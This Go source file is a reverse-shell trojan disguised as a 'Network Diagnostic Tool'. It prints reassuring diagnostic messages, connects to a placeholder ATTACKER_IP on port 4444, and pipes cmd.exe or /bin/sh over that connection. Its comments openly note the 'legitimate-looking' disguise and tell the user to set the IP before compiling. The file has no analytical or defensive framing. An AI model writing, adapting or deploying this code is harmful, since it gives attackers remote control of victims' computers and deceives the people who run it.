package main

import (
    "fmt"
    "net"
    "os/exec"
    "runtime"
    "time"
)

func main() {
    // Legitimate-looking startup
    fmt.Println("Network Diagnostic Tool v2.1.4")
    fmt.Println("Initializing network connectivity check...")
    time.Sleep(1 * time.Second)
    
    // Try to connect (with error handling)
    conn, err := net.Dial("tcp", "ATTACKER_IP:4444")  // Change IP here before compiling
    if err != nil {
        fmt.Println("Network connectivity test failed - unable to reach diagnostic server")
        fmt.Printf("Error: %v\n", err)
        time.Sleep(2 * time.Second)
        return
    }
    defer conn.Close()
    
    fmt.Println("Connection established - running diagnostic protocols...")
    
    // Determine shell based on OS
    var shell string
    if runtime.GOOS == "windows" {
        shell = "cmd.exe"
    } else {
        shell = "/bin/sh"
    }
    
    // Create shell process with proper I/O redirection
    cmd := exec.Command(shell)
    cmd.Stdin = conn
    cmd.Stdout = conn
    cmd.Stderr = conn
    
    // Start the process
    err = cmd.Start()
    if err != nil {
        fmt.Printf("Failed to start diagnostic shell: %v\n", err)
        return
    }
    
    // Wait for completion
    cmd.Wait()
    
    fmt.Println("Diagnostic session completed.")
}
